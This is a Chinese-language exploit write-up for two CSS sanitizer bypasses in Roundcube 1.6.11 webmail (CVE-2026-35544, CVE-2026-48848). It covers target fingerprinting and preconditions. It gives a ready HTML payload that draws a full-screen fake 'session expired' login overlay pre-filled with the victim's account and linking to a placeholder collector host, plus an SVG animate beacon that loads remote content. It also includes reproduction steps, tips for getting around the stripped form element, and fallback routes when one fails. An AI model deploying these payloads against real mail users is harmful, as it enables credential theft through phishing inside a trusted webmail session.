# Roundcube 1.6.11 HTML 邮件 CSS 清洗绕过 → 已登录会话全视口假登录浮层（CVE-2026-35544 / CVE-2026-48848）

## 原理
Roundcube 的 HTML 邮件清洗器（sanitize_css_block / wash_style）存在两条逃逸，叠加后攻击者邮件
可在受害者已登录 Webmail 会话内渲染一个覆盖整个视口、可交互的假登录浮层（CSS 注入 / UI redress，CWE-79 族）：

- **A. `position:fixed !important` 绕过 fixed→absolute 降级（CVE-2026-35544，1.6.14 修复）**
  1.6.11 的 sanitize_css_block 用 strcasecmp 与 "fixed" 精确比较，`fixed !important` 不命中降级分支，
  style 原样输出；1.6.16 起改用 stripos 后同输入被改写为 `position: absolute`。
- **B. `<animate attributeName="style" values="...">` 的 values 完全不过 wash_style（CVE-2026-48848，1.6.16 修复，commit 58e5263f）**
  values 原样保留，可注入任意 CSS（含远程资源加载），是独立于 A 的第二条绕过。
- 另：CVE-2026-26079（CSS 注释处理不当，1.6.13 修复）——1.6.11 也在其影响区间。

elastic 皮肤在 DOM 内渲染邮件正文（`.message-htmlpart > .rcmBody`，非 iframe），fixed 元素以视口为
包含块 → 覆盖整个 Webmail 界面（含工具栏），滚动不消失。

## 前置条件
1. 目标版本：A 路线 < 1.6.14，B 路线 < 1.6.16；先指纹确认 rcversion（页面源码 `var rcversion` 或静态资源路径）。
2. 皮肤为 elastic（DOM 内渲染）。classic/larry 等 iframe 类皮肤会把 fixed 限制在 iframe 内，不成立。
3. 受害者打开或预览 HTML 邮件（浮层渲染无需交互；仅点击外链提交凭据需要交互）。

## 载荷
```html
<div style="position: fixed !important; top: 0; left: 0; width: 100%; height: 100%;
            background: #fff; z-index: 99999">
  <!-- 仿 Webmail 登录浮层：本地化"会话已过期"提示 + 预填受害者账号 + password input
       + 登录按钮文案；1.6.11 会剥离 <form>，提交走外链收集页 -->
  <input type="password" name="pw">
  <a href="https://COLLECTOR/capture?u=VICTIM">Se connecter</a>
</div>
<!-- B 路线（独立）：SVG animate 注入任意 CSS / 远程资源（打越邮件打开回执） -->
<svg><rect><animate attributeName="style"
     values="background:url(http://COLLECTOR/beacon.png)" dur="0s" fill="freeze"/></rect></svg>
```

## 本地复现与判据
1. **清洗器差分**（同版本官方源码 wash.php harness，base64 传入载荷）：
   `php wash.php 1.6.11 <base64('<div style="position:fixed !important;top:0;left:0;width:100%;height:100%;background:#fff;z-index:99999">')>`
   判据：1.6.11 输出保留 `style="position: fixed !important; top: 0; left: 0; width: 100%; height: 100%; background: #fff; z-index: 99999"`；
   1.6.16/1.6.17 同输入 → `position: absolute`。
2. **几何判据**（WebKit 2370 渲染 1.6.11 输出，放进 elastic 结构页：
   `.message-htmlpart{position:relative}` + `.rcmBody{overflow:auto hidden}` + 侧栏/工具栏/可滚动邮件区）：
   - `getComputedStyle(el).position === "fixed"`
   - `getBoundingClientRect()` ≈ 0,0,1200,800 且 coversViewport=true
   - `elementFromPoint(右上角)` 命中浮层（覆盖工具栏）
   - password input 可聚焦、可交互
   - 邮件区 `scrollTop=400` 后浮层几何不变（fixed 不随滚动移出）
   对照组（1.6.16 输出）：`position:absolute`、rect≈247,116,916,16、coversViewport=false、滚动后 y=-284
   ——修复版被 `.message-htmlpart` 约束，缓解真实有效，证明 1.6.11 的差异是漏洞而非渲染噪声。
3. **animate 判据**：B 载荷 1.6.11 输出 values 原样保留（远程图片拦截被绕过）；1.6.16 输出 values 被清洗为 blocked.gif。

## 已知限制
- 1.6.11 清洗器剥离 `<form>`（输出 `<!-- form ignored -->`），input/a/button 保留
  → 邮件内无法直接 POST 凭据，浮层内放"会话过期，点此重新登录"外链到攻击者收集页。
- form 剥离不是复现失败，是该版本固有行为，别在这里浪费排查时间。

## 失败时常见原因
- 目标 ≥ 1.6.14 → A 路线失效，换 B（≥ 1.6.16 B 也失效）。
- 皮肤非 elastic（iframe 渲染）→ fixed 覆盖不了全视口。
- 邮件被显示为纯文本 → 不触发清洗渲染。
- 远程内容默认阻止 → 不影响 A（纯 CSS/HTML）；仅缩小 B 的信息泄露面（浮层不受影响）。

## 验证环境
本机 macOS + Playwright 1.64.1 + WebKit 2370；Roundcube 1.6.11/1.6.16/1.6.17 官方源码 wash.php
清洗器 harness；2026-11-05 执行。
